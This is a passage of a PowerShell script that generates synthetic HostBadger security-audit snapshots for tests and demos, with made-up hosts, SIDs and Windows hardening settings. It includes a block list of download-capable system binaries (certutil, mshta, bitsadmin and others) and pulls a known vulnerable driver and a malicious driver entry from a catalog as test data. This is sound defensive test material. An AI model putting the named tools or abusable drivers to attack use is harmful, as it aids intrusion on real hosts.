<#
.SYNOPSIS
    Writes synthetic HostBadger snapshots for tests and demos. No real host
    data: names, SIDs and paths are made up.
.PARAMETER Scenario
    weak      a neglected domain workstation: triggers nearly every check
    hardened  a well configured member server: two Low findings (built-in
              Administrator under LAPS, a server admin group)
    laptop    a managed laptop: TPM-only BitLocker, Windows support ending
              soon, a narrow Defender exclusion
    dc        a domain controller with the DC-only problems
    partial   collected as a standard user, Defender in passive mode, ACLs
              skipped: shows the "not evaluated" handling
.PARAMETER OutFile
    Where to write the JSON.
.PARAMETER CollectedAtUtc
    Collection time (default 2026-10-01T08:00:00Z, so ages are stable).
#>
param(
    [ValidateSet('weak', 'hardened', 'laptop', 'dc', 'partial', 'dc2016', 'srv2025')][string]$Scenario = 'weak',
    [Parameter(Mandatory)][string]$OutFile,
    [string]$CollectedAtUtc = '2026-10-01T08:00:00Z'
)

$domainSid = 'S-1-5-21-1111111111-2222222222-3333333333'
$machineSid = @{ weak = 'S-1-5-21-4000000001-4000000002-4000000003'; hardened = 'S-1-5-21-5000000001-5000000002-5000000003'
    laptop = 'S-1-5-21-7000000001-7000000002-7000000003'; dc = $domainSid; partial = 'S-1-5-21-6000000001-6000000002-6000000003' }[$Scenario]
$name = @{ weak = 'WKS-ACCT-017'; hardened = 'SRV-APP-02'; laptop = 'LT-SALES-112'; dc = 'DC01'; partial = 'WKS-HR-004'; dc2016 = 'DC16-01'; srv2025 = 'SRV-2025-01' }[$Scenario]
$role = @{ weak = 'workstation'; hardened = 'server'; laptop = 'workstation'; dc = 'dc'; partial = 'workstation'; dc2016 = 'dc'; srv2025 = 'server' }[$Scenario]

function Svc([string]$n, [string]$path, [string]$exe, [string]$account = 'LocalSystem', [string]$state = 'Running', $writable = @(), $ancestors = @(), $perms = @()) {
    $starters = @(@($perms) | Where-Object { $_ -and "$($_.rights)" -match 'Start' } | ForEach-Object { $_.sid })
    [ordered]@{ name = $n; displayName = $n; startMode = 'Auto'; state = $state; account = $account; pathName = $path; executable = $exe; writableBy = @($writable); ancestorControl = @($ancestors)
        startableBy = $starters; permissionsRead = $true; permissions = @($perms) }
}
function SvcPerm([string]$sid, [string]$rights) { [ordered]@{ sid = $sid; rights = $rights } }
# One loaded profile's Office macro policies, the same value in Word, Excel and PowerPoint.
function OfficeProfile($block, $vba, $packager, $scan) {
    $p = [ordered]@{}
    foreach ($a in 'Word', 'Excel', 'PowerPoint') { $p["blockInternet$a"] = $block; $p["vbaWarnings$a"] = $vba; $p["packagerPrompt$a"] = $packager }
    $p.macroRuntimeScanScope = $scan
    $p
}
function W([string]$scope, [string]$sid, [string]$rights = 'Modify, Synchronize') { [ordered]@{ scope = $scope; sid = $sid; rights = $rights } }
function Audit([string]$guid, [int]$value, [string]$n) { [ordered]@{ name = $n; guid = $guid; inclusion = ''; value = $value } }

$allAudit = @(
    @('0cce923f-69ae-11d9-bed3-505054503030', 'Credential Validation'), @('0cce9242-69ae-11d9-bed3-505054503030', 'Kerberos Authentication Service'),
    @('0cce9240-69ae-11d9-bed3-505054503030', 'Kerberos Service Ticket Operations'), @('0cce9237-69ae-11d9-bed3-505054503030', 'Security Group Management'),
    @('0cce9235-69ae-11d9-bed3-505054503030', 'User Account Management'), @('0cce923c-69ae-11d9-bed3-505054503030', 'Directory Service Changes'),
    @('0cce922b-69ae-11d9-bed3-505054503030', 'Process Creation'), @('0cce9215-69ae-11d9-bed3-505054503030', 'Logon'),
    @('0cce9217-69ae-11d9-bed3-505054503030', 'Account Lockout'), @('0cce921b-69ae-11d9-bed3-505054503030', 'Special Logon'),
    @('0cce9227-69ae-11d9-bed3-505054503030', 'Other Object Access Events'), @('0cce922f-69ae-11d9-bed3-505054503030', 'Audit Policy Change'),
    @('0cce9230-69ae-11d9-bed3-505054503030', 'Authentication Policy Change'), @('0cce9228-69ae-11d9-bed3-505054503030', 'Sensitive Privilege Use'),
    @('0cce9211-69ae-11d9-bed3-505054503030', 'Security System Extension'), @('0cce9212-69ae-11d9-bed3-505054503030', 'System Integrity'),
    @('0cce9239-69ae-11d9-bed3-505054503030', 'Application Group Management'), @('0cce9248-69ae-11d9-bed3-505054503030', 'Plug and Play Events'),
    @('0cce9249-69ae-11d9-bed3-505054503030', 'Group Membership'), @('0cce9216-69ae-11d9-bed3-505054503030', 'Logoff'),
    @('0cce921c-69ae-11d9-bed3-505054503030', 'Other Logon/Logoff Events'), @('0cce9244-69ae-11d9-bed3-505054503030', 'Detailed File Share'),
    @('0cce9224-69ae-11d9-bed3-505054503030', 'File Share'), @('0cce9245-69ae-11d9-bed3-505054503030', 'Removable Storage'),
    @('0cce9231-69ae-11d9-bed3-505054503030', 'Authorization Policy Change'), @('0cce9232-69ae-11d9-bed3-505054503030', 'MPSSVC Rule-Level Policy Change'),
    @('0cce9234-69ae-11d9-bed3-505054503030', 'Other Policy Change Events'), @('0cce9213-69ae-11d9-bed3-505054503030', 'IPsec Driver'),
    @('0cce9214-69ae-11d9-bed3-505054503030', 'Other System Events'), @('0cce9210-69ae-11d9-bed3-505054503030', 'Security State Change'),
    @('0cce9236-69ae-11d9-bed3-505054503030', 'Computer Account Management'), @('0cce9238-69ae-11d9-bed3-505054503030', 'Distribution Group Management'),
    @('0cce923a-69ae-11d9-bed3-505054503030', 'Other Account Management Events'), @('0cce923b-69ae-11d9-bed3-505054503030', 'Directory Service Access')
)
$fullAudit = @($allAudit | ForEach-Object { Audit $_[0] 3 $_[1] })
$standardAsr = @(
    [ordered]@{ id = '9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2'; action = 1 }, [ordered]@{ id = '56a863a9-875e-4185-98a7-b882c64b5ce5'; action = 1 },
    [ordered]@{ id = 'e6db77e5-3df2-4cf1-b95a-636979351e5b'; action = 1 })
# DISA STIG registry values: every rule of data\stig-catalog.json at a value that satisfies it.
function Get-StigCompliantValue($e) {
    $x = $e.x
    $raw = switch ($x.op) {
        'eq' { $x.v }
        'in' { @($x.v)[0] }
        'range' { if ($null -ne $x.min) { $x.min } else { $x.max } }
        default { $null }
    }
    if ($null -eq $raw) { return $null }
    if ($e.t -eq 'D') { return [int64]$raw }
    return "$raw"
}
$stigMachine = New-Object System.Collections.Generic.List[object]
$stigUser = New-Object System.Collections.Generic.List[object]
# The catalog is an object with its releases and its rules; an older one is the rules alone.
$stigRaw = ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText((Join-Path $PSScriptRoot '..\data\stig-catalog.json')))
$stigEntries = if ($stigRaw.PSObject.Properties['rules']) { $stigRaw.rules } else { $stigRaw }
# Kernel drivers: stock ones whose hashes match nothing, and two from the LOLDrivers catalog shipped in
# data\ (taken from it, so the scenario follows a catalog update): RTCore64.sys, a verified vulnerable
# driver, and the first verified malicious one.
$drvCatalog = @((ConvertFrom-Json -InputObject ([System.IO.File]::ReadAllText((Join-Path $PSScriptRoot '..\data\vulnerable-drivers.json')))).entries | ForEach-Object { $_ })
$drvVulnerable = $drvCatalog | Where-Object { $_.n -eq 'RTCore64.sys' -and $_.v -and $_.c -eq 'V' } | Select-Object -First 1
$drvMalicious = $drvCatalog | Where-Object { $_.c -eq 'M' -and $_.v } | Select-Object -First 1
function Drv([string]$Name, [string]$Path, [string]$Hash, [string]$State = 'Running', [string]$Start = 'System') { [ordered]@{ name = $Name; state = $State; startMode = $Start; path = $Path; sha256 = $Hash } }
$baseDrivers = @(
    (Drv 'ACPI' 'C:\Windows\system32\drivers\ACPI.sys' ('a1' * 32) 'Running' 'Boot'),
    (Drv 'disk' 'C:\Windows\system32\drivers\disk.sys' ('b2' * 32) 'Running' 'Boot'),
    (Drv 'WdFilter' 'C:\Windows\system32\drivers\wd\WdFilter.sys' ('c3' * 32) 'Running' 'Boot')
)
foreach ($e in @($stigEntries | ForEach-Object { $_ })) {
    $v = Get-StigCompliantValue $e
    if ($null -eq $v) { continue }
    $row = [ordered]@{ k = $e.k; n = $e.n; v = $v; p = $e.p }
    if ($e.h -eq 'U') { $stigUser.Add($row) } else { $stigMachine.Add($row) }
}
# Drops the first $Count values of a product (they become "not configured") from a list.
function Remove-StigValues($List, [string]$Product, [int]$Count) {
    $drop = @($List | Where-Object { $_.p -eq $Product } | Select-Object -First $Count)
    return @($List | Where-Object { $drop -notcontains $_ })
}
# $Os is the Windows STIG product that applies to the host ('win10', 'win11', 'srv2022ms', 'srv2019dc'...):
# the Windows STIGs can ask for different values on the same key, and a host is only one of them.
function Get-StigSection($Machine, $User, $Products, [string]$Os = '') {
    $keep = { $_.p -notin 'win10', 'win11', 'srv2016dc', 'srv2016ms', 'srv2019dc', 'srv2019ms', 'srv2022dc', 'srv2022ms', 'srv2025dc', 'srv2025ms' -or $_.p -eq $Os }
    $Machine = @($Machine | Where-Object $keep); $User = @($User | Where-Object $keep)
    [ordered]@{
        products = $Products
        machine  = @($Machine | ForEach-Object { [ordered]@{ k = $_.k; n = $_.n; v = $_.v } })
        users    = @([ordered]@{ sid = 'S-1-5-21-5000000001-5000000002-5000000003-1001'; values = @($User | ForEach-Object { [ordered]@{ k = $_.k; n = $_.n; v = $_.v } }) })
    }
}
$otherAsrIds = @('7674ba52-37eb-4a4f-a9a1-f0f9a1619a2c', 'd4f940ab-401b-4efc-aadc-ad5f3c50688a', 'be9ba2d9-53ea-4cdc-84e5-9b1eeee46550', '01443614-cd74-433a-b99e-2ecdc07bfc25',
    '5beb7efe-fd9a-4556-801d-275e5ffc04cc', 'd3e037e1-3eb8-44c8-a917-57927947596d', '3b576869-a4ec-4529-8536-b80a7769e899', '75668c1f-73b5-4cf0-bb93-3ecf5cb7cc84',
    '26190899-1602-49e8-8b27-eb1d0a1ce869', 'd1e49aac-8f56-4280-b9ba-993a6d77406c', 'b2b3f03d-6a65-4f7b-a9c7-1c7ef74a9ba4', '92e97fa1-2edf-4476-bdd6-9dd0b4dddc7b',
    'c1db55ab-c21a-4637-bb3f-a12568109d35', '33ddedf1-c6e0-47cb-833e-de6133960387', 'c0033c00-d16d-4114-a5a0-dc9b3a7d2ceb')
$allAsr = @($standardAsr) + @($otherAsrIds | ForEach-Object { [ordered]@{ id = $_; action = 1 } })
$schannelClean = [ordered]@{
    protocols = @('SSL 2.0', 'SSL 3.0', 'TLS 1.0', 'TLS 1.1' | ForEach-Object { $p = $_; 'Server', 'Client' | ForEach-Object { [ordered]@{ name = $p; side = $_; enabled = $null; disabledByDefault = $null } } })
    ciphers   = @('NULL', 'DES 56/56', 'RC2 40/128', 'RC2 56/128', 'RC2 128/128', 'RC4 40/128', 'RC4 56/128', 'RC4 64/128', 'RC4 128/128', 'Triple DES 168' | ForEach-Object { [ordered]@{ name = $_; enabled = $null } })
    cipherSuitePolicy = $null
}
$baseServices = @(
    (Svc 'Dnscache' 'C:\Windows\system32\svchost.exe -k NetworkService -p' 'C:\Windows\system32\svchost.exe' 'NT AUTHORITY\NetworkService'),
    (Svc 'CSFalconService' '"C:\Program Files\CrowdStrike\CSFalconService.exe"' 'C:\Program Files\CrowdStrike\CSFalconService.exe'),
    (Svc 'Spooler' 'C:\Windows\System32\spoolsv.exe' 'C:\Windows\System32\spoolsv.exe' 'LocalSystem' $(if ($Scenario -eq 'hardened') { 'Stopped' } else { 'Running' }))
)

# CIS-conformant local policy: who holds each right (SIDs), and the account policy.
$A = 'S-1-5-32-544'; $RDU = 'S-1-5-32-555'; $USR = 'S-1-5-32-545'; $GST = 'S-1-5-32-546'; $LOCACC = 'S-1-5-113'
$cleanRights = [ordered]@{
    SeTrustedCredManAccessPrivilege = @(); SeNetworkLogonRight = @($A, $RDU); SeTcbPrivilege = @(); SeInteractiveLogonRight = @($A, $USR)
    SeRemoteInteractiveLogonRight = @($A, $RDU); SeBackupPrivilege = @($A); SeCreatePagefilePrivilege = @($A); SeCreateTokenPrivilege = @()
    SeCreatePermanentPrivilege = @(); SeDebugPrivilege = @($A); SeEnableDelegationPrivilege = @(); SeRemoteShutdownPrivilege = @($A)
    SeLoadDriverPrivilege = @($A); SeLockMemoryPrivilege = @(); SeSecurityPrivilege = @($A); SeRelabelPrivilege = @()
    SeSystemEnvironmentPrivilege = @($A); SeManageVolumePrivilege = @($A); SeProfileSingleProcessPrivilege = @($A); SeRestorePrivilege = @($A)
    SeTakeOwnershipPrivilege = @($A)
    SeDenyNetworkLogonRight = @($GST, $LOCACC); SeDenyBatchLogonRight = @($GST); SeDenyServiceLogonRight = @($GST)
    SeDenyInteractiveLogonRight = @($GST); SeDenyRemoteInteractiveLogonRight = @($GST, $LOCACC)
}
# Servers follow the member server and domain controller variants of the CIS Server benchmarks.
$AUTH = 'S-1-5-11'; $EDC = 'S-1-5-9'
if ($role -eq 'server') {
    $cleanRights.SeNetworkLogonRight = @($A, $AUTH); $cleanRights.SeInteractiveLogonRight = @($A)
    $cleanRights.SeDenyNetworkLogonRight = @($GST, 'S-1-5-114')
}
elseif ($role -eq 'dc') {
    $cleanRights.SeNetworkLogonRight = @($A, $AUTH, $EDC); $cleanRights.SeInteractiveLogonRight = @($A, $EDC); $cleanRights.SeRemoteInteractiveLogonRight = @($A)
    $cleanRights.SeEnableDelegationPrivilege = @($A); $cleanRights.SeMachineAccountPrivilege = @($A)
    $cleanRights.SeDenyNetworkLogonRight = @($GST); $cleanRights.SeDenyRemoteInteractiveLogonRight = @($GST)
}

# ------------------------------------------------------------------ hardened baseline
$s = [ordered]@{
    meta                 = [ordered]@{
        tool = 'HostBadger'; kind = 'host'; computerName = $name; schemaVersion = 1; collectorVersion = '1.0'; synthetic = $true
        collectedAtUtc = $CollectedAtUtc; collectedBy = 'NT AUTHORITY\SYSTEM'; runningAsSystem = $true; runningAsAdmin = $true; psVersion = '5.1.20348.2849'
        options = [ordered]@{ skipAcl = $false; checkUpdates = $false }
        sectionsCollected = @('host', 'patches', 'defender', 'bitlocker', 'boot', 'credentialProtection', 'network', 'remoteAccess', 'localAccounts', 'laps', 'uac', 'powershell', 'audit', 'securityPolicy', 'hardening', 'stig', 'software', 'appx', 'services', 'drivers', 'scheduledTasks', 'autoruns', 'writablePaths', 'credentialExposure', 'persistence', 'certificates', 'wifi', 'browserExtensions', 'loadPoints', 'tamper', 'localGroups', 'shares', 'dns', 'surface', 'eventIndicators', 'adcs')
        collectionErrors = @()
    }
    host                 = [ordered]@{
        name = $name; dnsDomain = 'corp.example'; partOfDomain = $true; domainRole = @{ workstation = 1; server = 3; dc = 5 }[$role]; role = $role; machineSid = $machineSid
        manufacturer = 'Contoso'; model = 'Virtual'; hypervisor = $true
        os = [ordered]@{ caption = 'Microsoft Windows Server 2022 Standard'; version = '10.0.20348'; build = 20348; ubr = 4171; displayVersion = '21H2'; editionId = 'ServerStandard'; productType = 3; architecture = '64-bit'; installDateUtc = '2024-02-01T10:00:00Z'; lastBootUtc = '2026-09-20T03:00:00Z' }
    }
    patches              = [ordered]@{ hotfixes = @([ordered]@{ id = 'KB5065306'; description = 'Security Update'; installedOnUtc = '2026-09-10T00:00:00Z' }); lastUpdateInstalledUtc = '2026-09-10T03:12:00Z'; rebootPending = [ordered]@{ cbs = $false; windowsUpdate = $false } }
    defender             = [ordered]@{ present = $true; amRunningMode = 'Normal'; amServiceEnabled = $true; antivirusEnabled = $true; realTimeProtectionEnabled = $true; behaviorMonitorEnabled = $true; ioavProtectionEnabled = $true; isTamperProtected = $true; signatureUpdatedUtc = '2026-09-30T22:00:00Z'; exclusionsReadable = $true; exclusionPaths = @(); exclusionExtensions = @(); exclusionProcesses = @(); asrExclusions = @(); asrRuleExclusions = @(); asrRules = $allAsr; puaProtection = 1; networkProtection = 1; controlledFolderAccess = 1; mapsReporting = 2; disableBlockAtFirstSeen = $false; disableScriptScanning = $false
        disableArchiveScanning = $false; disableScanningNetworkFiles = $false; threatDefaultActions = [ordered]@{ severe = 0; high = 0; moderate = 0; low = 0 }; threatIdAllowCount = 0; bruteForceProtection = 1; remoteEncryptionProtection = 1 }
    bitlocker            = [ordered]@{ featureInstalled = $true; volumes = @([ordered]@{ mountPoint = 'C:'; volumeType = 'OperatingSystem'; protectionStatus = 'On'; volumeStatus = 'FullyEncrypted'; encryptionMethod = 'XtsAes256'; keyProtectors = @('Tpm', 'RecoveryPassword') }) }
    # Secure Boot on, and the recovery environment turned off on a server nobody recovers by hand.
    boot                 = [ordered]@{ secureBootEnabled = $true; firmware = 'UEFI'
        secureBootServicing = [ordered]@{ uefiCa2023Status = 'Updated'; uefiCa2023Capable = 2; uefiCa2023Error = $null; availableUpdates = 16384 }
        winRe = [ordered]@{ configured = $true; enabled = $false; installState = 1; staged = $false; imagePath = $null; imageModifiedUtc = $null; imageReadable = $false } }
    credentialProtection = [ordered]@{ runAsPPL = 2; lsaCfgFlags = 1; credentialGuardRunning = $true; hvciRunning = $true; vbsStatus = 2; wdigestUseLogonCredential = 0; cachedLogonsCount = '1'; lmCompatibilityLevel = 5; noLmHash = 1; restrictAnonymous = 1; restrictAnonymousSam = 1
        securityPropertiesAvailable = @(1, 2, 3, 5, 6, 7); restrictRemoteSam = 'O:BAG:BAD:(A;;RC;;;BA)' }
    network             = [ordered]@{
        smb1ServerEnabled = $false; smbServerSigningRequired = $true; smbClientSigningRequired = $true; smbServerEncryptData = $true; llmnrPolicyEnableMulticast = 0; mdnsPolicyEnable = 0; mdnsServiceEnable = $null
        netbios = @([ordered]@{ adapter = 'vmxnet3 Ethernet Adapter'; tcpipNetbiosOptions = 2 })
        firewallProfiles = @('Domain', 'Private', 'Public' | ForEach-Object { [ordered]@{ name = $_; enabled = $true; defaultInboundAction = 'Block'; logBlocked = 'True' } })
        listening = @([ordered]@{ protocol = 'tcp'; address = '0.0.0.0'; port = 445; process = 'System' }, [ordered]@{ protocol = 'tcp'; address = '0.0.0.0'; port = 443; process = 'w3wp' }, [ordered]@{ protocol = 'tcp'; address = '127.0.0.1'; port = 6379; process = 'redis-server' })
        portProxy = @()
    }
    remoteAccess         = [ordered]@{ rdpEnabled = $true; rdpNlaRequired = $true }
    localAccounts        = [ordered]@{
        users = @(
            [ordered]@{ name = 'LocalAdm'; sid = "$machineSid-500"; enabled = $true; passwordRequired = $true; passwordExpires = $false; lastLogonUtc = '2026-09-28T07:30:00Z'; passwordLastSetUtc = '2026-09-25T00:00:00Z' },
            [ordered]@{ name = 'Guest'; sid = "$machineSid-501"; enabled = $false; passwordRequired = $false; passwordExpires = $false; lastLogonUtc = $null; passwordLastSetUtc = $null })
        administrators = @([ordered]@{ path = "$name/LocalAdm"; sid = "$machineSid-500"; class = 'User' }, [ordered]@{ path = 'CORP/Domain Admins'; sid = "$domainSid-512"; class = 'Group' }, [ordered]@{ path = 'CORP/Server Admins'; sid = "$domainSid-1105"; class = 'Group' })
        administratorsReadable = $true
    }
    laps                 = [ordered]@{ windowsLapsPolicyRoot = 'gpo'; windowsLapsBackupDirectory = 2; windowsLapsPasswordExpirationProtection = 1; legacyLapsEnabled = $null; legacyLapsCseInstalled = $false }
    uac                  = [ordered]@{ enableLua = 1; consentPromptBehaviorAdmin = 2; localAccountTokenFilterPolicy = $null; filterAdministratorToken = 1; alwaysInstallElevated = $null
        alwaysInstallElevatedUsers = @(); alwaysInstallElevatedUserHives = 1 }
    powershell           = [ordered]@{ scriptBlockLogging = 1; moduleLogging = 1; moduleLoggingNames = @('*'); transcription = 1; transcriptionDir = '%ProgramData%\PSTranscripts'; v2EngineVersion = ''; v2EngineFile = $false; v2ClrFile = $false }
    audit                = [ordered]@{ processCreationIncludeCmdLine = 1; securityLogMaxSizeBytes = 1073741824; subcategories = $fullAudit }
    securityPolicy       = [ordered]@{
        systemAccess = [ordered]@{ PasswordHistorySize = 24; MaximumPasswordAge = 365; MinimumPasswordAge = 1; MinimumPasswordLength = 14; PasswordComplexity = 1; ClearTextPassword = 0
            LockoutBadCount = 5; LockoutDuration = 15; ResetLockoutCount = 15; AllowAdministratorLockout = 1 }
        privilegeRights = $cleanRights
    }
    hardening            = [ordered]@{
        schannel = $schannelClean; ldapServer = [ordered]@{ integrity = 2; channelBinding = 2 }; pointAndPrint = [ordered]@{ restrictDriverInstallToAdmins = 1; noWarningNoElevationOnInstall = 0; noWarningNoElevationOnUpdate = 0 }
        smbInsecureGuestAuth = 0; ldapClientIntegrity = 1; ntlmMinClientSec = 537395200; ntlmMinServerSec = 537395200
        allowNullSessionFallback = 0; allowOnlineId = 0; everyoneIncludesAnonymous = 0; limitBlankPasswordUse = 1; forceGuest = 0
        enablePlainTextPassword = 0; nullSessionPipesCount = 0; nullSessionPipesNonDcCount = 0; nullSessionSharesCount = 0; restrictNullSessAccess = 1
        netlogon = [ordered]@{ requireSignOrSeal = 1; sealSecureChannel = 1; signSecureChannel = 1; requireStrongKey = 1; disablePasswordChange = 0; maximumPasswordAge = 30; refusePasswordChange = 0; vulnerableChannelAllowListPresent = $false }
        serverLogon = [ordered]@{ submitControl = 0; shutdownWithoutLogon = 0; forceUnlockLogon = 1 }
        winrm = [ordered]@{ clientAllowBasic = 0; clientAllowUnencryptedTraffic = 0; clientAllowDigest = 0; serviceAllowBasic = 0; serviceAllowUnencryptedTraffic = 0; serviceDisableRunAs = 1; serviceAllowAutoConfig = 0 }
        firewallPolicy = [ordered]@{ domainDisableNotifications = 1; privateDisableNotifications = 1; publicDisableNotifications = 1 }
        certPaddingCheck = '1'; certPaddingCheckWow = '1'; is64BitOs = $true
        bitlockerPolicy = [ordered]@{ DisableExternalDMAUnderLock = 1; RDVDenyWriteAccess = 1; OSHardwareEncryption = 0; UseTPMPIN = 1; FDVDiscoveryVolumeType = '' }
        rdpPolicy = [ordered]@{ securityLayer = 2;minEncryptionLevel = 3; promptForPassword = 1; encryptRpcTraffic = 1; disableDriveRedirection = 1 }
        serverSmb = [ordered]@{ minSmb2Dialect = 785; clientRequireEncryption = 1 }
        defenderPolicy = [ordered]@{ hideExclusionsFromLocalUsers = 1; quickScanIncludeExclusions = 1 }
        terminalServicesPolicy = [ordered]@{ perSessionTempDir = 1; singleSessionPerUser = 1 }
        serverPolicy = [ordered]@{ disableMotwInsecureCopy = 0; ipv6DefaultDnsDisabled = 1; ieFeedBasicAuthInClear = 0; ldapClientConfidentiality = 1; samNgcRocaValidation = 1; auditNtlmInDomain = 7; appInstaller = [ordered]@{ localArchiveMalwareScanOverride = 0; bypassCertPinningForStore = 0; commandLineInterfaces = 0 } }
        explorer = [ordered]@{ noDriveTypeAutoRun = 255; noAutorun = 1; noAutoplayForNonVolume = 1 }
        winlogon = [ordered]@{ autoAdminLogon = '0'; defaultPasswordPresent = $false }
        interactiveLogon = [ordered]@{ inactivityTimeoutSecs = 900; legalNoticeTextSet = $true; legalNoticeCaptionSet = $true; dontDisplayLastUserName = 1; disableCad = 0 }
        uacExtra = [ordered]@{ enableInstallerDetection = 1; enableSecureUiaPaths = 1; promptOnSecureDesktop = 1; enableVirtualization = 1 }
        wpadDisabled = 1; allowTelemetry = 1; noAutoUpdate = 0; enableSmartScreen = 1
        # Script types open as text, the download tools are blocked outbound, programs don't run from USB.
        fileAssociations = @(foreach ($e in '.js', '.jse', '.vbs', '.vbe', '.wsf', '.wsh', '.hta', '.scr', '.bat', '.cmd', '.ps1', '.reg') { [ordered]@{ ext = $e; progId = 'txtfile'; openCommand = '%SystemRoot%\system32\NOTEPAD.EXE %1' } })
        scriptHostEnabled = $null
        lolbinOutboundBlocks = @(foreach ($l in 'certutil.exe', 'mshta.exe', 'wscript.exe', 'cscript.exe', 'regsvr32.exe', 'wmic.exe', 'bitsadmin.exe') { [ordered]@{ program = $l; store = 'gpo' } })
        removableStorage = [ordered]@{ denyAll = $null; disksDenyRead = $null; disksDenyWrite = $null; disksDenyExecute = 1 }
        eventLogs = @([ordered]@{ name = 'Application'; maxSizeBytes = 33554432 }, [ordered]@{ name = 'System'; maxSizeBytes = 33554432 })
        mrxsmb10Start = 4; disableExceptionChainValidation = 0; safeDllSearchMode = 1; addPrinterDrivers = 1; disableDomainCreds = 1
        ipStack = [ordered]@{ disableIpSourceRoutingV4 = 2; disableIpSourceRoutingV6 = 2; enableIcmpRedirect = 0 }
        # Essential Eight: WDAC enforced, .NET 3.5 off, no IE11, Remote Credential Guard required and
        # accepted, Office macros locked down by policy in the one loaded profile.
        appControl = [ordered]@{ umci = 2; kmci = 2; smartAppControl = 0; psLockdownPolicy = $null
            appLocker = [ordered]@{ exe = [ordered]@{ mode = $null; rules = 0 }; dll = [ordered]@{ mode = $null; rules = 0 }; script = [ordered]@{ mode = $null; rules = 0 }; msi = [ordered]@{ mode = $null; rules = 0 }; appx = [ordered]@{ mode = $null; rules = 0 } } }
        optionalFeatures = [ordered]@{ netFx3 = 2; internetExplorer = $null }
        ieDisabledByPolicy = $null
        credentialsDelegation = [ordered]@{ allowProtectedCreds = 1; restrictedRemoteAdministration = 1; restrictedRemoteAdministrationType = 2 }
        officeInstalled = $true
        officeUserPolicy = @((OfficeProfile 1 3 2 2))
        kerberosEncryptionTypes = 2147483640; wefSubscriptionManager = $true
        # Updates from a WSUS server over TLS, the browsers' own session protection left alone, and
        # one App Control policy that says nothing about the security agent.
        windowsUpdateSource = [ordered]@{ useWuServer = 1; server = 'https://wsus.corp.example:8531'; serverScheme = 'https'; statusServer = 'https://wsus.corp.example:8531'; proxyBehavior = $null; trustedPublisher = 1 }
        browserSecurity = @()
        ciPolicies = @([ordered]@{ file = '{A6368F33-1FA4-4F12-B3F4-6B5B1F6E7A11}.cip'; length = 54320; modifiedUtc = '2026-02-01T08:00:00Z'; fileNames = @('setup.exe', 'contoso-erp.exe', 'msbuild.exe') })
        # Exploit protection at the Windows defaults, the newer VBS protections and Enhanced Phishing
        # Protection on, NTLM audited, signed AMSI providers only, Administrator protection, no standby
        # with BitLocker, and the optional protections Windows leaves off.
        exploitProtection = [ordered]@{ dep = 0; bottomUpAslr = 0; highEntropyAslr = 0; forceRelocate = 0; cfg = 0; terminateOnHeapError = 0 }
        deviceGuardPolicy = [ordered]@{ hvciMatRequired = 1; systemGuardLaunch = 1; kernelShadowStacks = 1 }
        phishingProtection = [ordered]@{ captureThreatWindow = 1; notifyMalicious = 1; notifyPasswordReuse = 1; notifyUnsafeApp = 1; serviceEnabled = 1 }
        ntlmAudit = [ordered]@{ auditReceiving = 2; restrictSending = 1 }
        amsiFeatureBits = 2; uacAdminApprovalType = 2
        bitlockerExposure = [ordered]@{ standbyOnBattery = 0; standbyPluggedIn = 0; machineLockoutThreshold = 10 }
        osExtras = [ordered]@{ svchostMitigation = 1; lmhosts = 0; smartNameResolutionOff = 1; lockedUserInfo = 3; kerberosArmor = 1 }
        # CredSSP patched peers only, delegation to named servers, no WinRM wildcard, shadowing with consent,
        # no Remote Assistance, no DSRM logon, no sudo, no developer mode, Recall feature not installed.
        credsspDelegation = [ordered]@{ encryptionOracle = 0
            AllowDefaultCredentials = [ordered]@{ on = $null; servers = @() }; AllowDefCredentialsWhenNTLMOnly = [ordered]@{ on = $null; servers = @() }
            AllowSavedCredentials = [ordered]@{ on = $null; servers = @() }; AllowSavedCredentialsWhenNTLMOnly = [ordered]@{ on = $null; servers = @() }
            AllowFreshCredentials = [ordered]@{ on = 1; servers = @('TERMSRV/rds01.corp.example') }; AllowFreshCredentialsWhenNTLMOnly = [ordered]@{ on = $null; servers = @() } }
        winrmClient = [ordered]@{ trustedHosts = ''; policyTrustedHosts = $null; policyTrustedHostsList = '' }
        remoteSessionControl = [ordered]@{ shadowPolicy = 1; shadowLocal = 1; offerPolicy = 0; offerFullControl = $null; solicitedPolicy = 0; solicitedLocal = 0 }
        dsrmAdminLogonBehavior = $null
        sudo = [ordered]@{ enabled = $null; policy = $null }
        developerMode = [ordered]@{ allowDevelopment = 0; policyAllowDevelopment = $null }
        recall = [ordered]@{ feature = 2; disableAiDataAnalysis = $null; allowRecallEnablement = $null }
    }
    # The baseline is a Windows Server 2022 member server; the scenarios set their own product.
    stig                 = Get-StigSection $stigMachine $stigUser ([ordered]@{ edge = $true; chrome = $true; firefox = $true; office = $true }) 'srv2022ms'
    software             = @(
        [ordered]@{ name = 'Microsoft Visual C++ 2022 Redistributable (x64) - 14.38.33135'; version = '14.38.33135.0'; publisher = 'Microsoft Corporation' },
        [ordered]@{ name = 'CrowdStrike Windows Sensor'; version = '7.10.18605.0'; publisher = 'CrowdStrike, Inc.' },
        [ordered]@{ name = 'Notepad++ (64-bit x64)'; version = '8.6.2'; publisher = 'Notepad++ Team' })
    sqlServer            = @()
    appx                 = @([ordered]@{ name = 'Microsoft.WindowsCalculator'; provisioned = $true; users = 1 }, [ordered]@{ name = 'Microsoft.Windows.Photos'; provisioned = $true; users = 1 })
    updatesPending       = $null
    services             = $baseServices
    drivers              = [ordered]@{ list = $baseDrivers; blocklistEnable = 1 }
    scheduledTasks       = @([ordered]@{ path = '\'; name = 'Backup'; state = 'Ready'; userId = 'SYSTEM'; groupId = ''; logonType = 'ServiceAccount'; runLevel = 'Highest'; author = 'CORP\backupadm'
            actions = @([ordered]@{ execute = 'C:\Program Files\Backup\agent.exe'; arguments = '-p ***'; executable = 'C:\Program Files\Backup\agent.exe'; writableBy = @() }) })
    autoruns             = @([ordered]@{ location = 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; name = 'SecurityHealth'; command = '%windir%\system32\SecurityHealthSystray.exe'; executable = 'C:\Windows\system32\SecurityHealthSystray.exe'; writableBy = @() })
    # The stock PATH, nobody but the administrators can write it; no program folder users can write.
    writablePaths        = [ordered]@{
        systemPath  = @([ordered]@{ dir = 'C:\Windows\system32'; exists = $true; parent = ''; writableBy = @() }, [ordered]@{ dir = 'C:\Windows'; exists = $true; parent = ''; writableBy = @() })
        programDirs = @() }
    # Nothing left on disk; Windows' own persistence entries, signed by Microsoft; no root added; one WPA2 network.
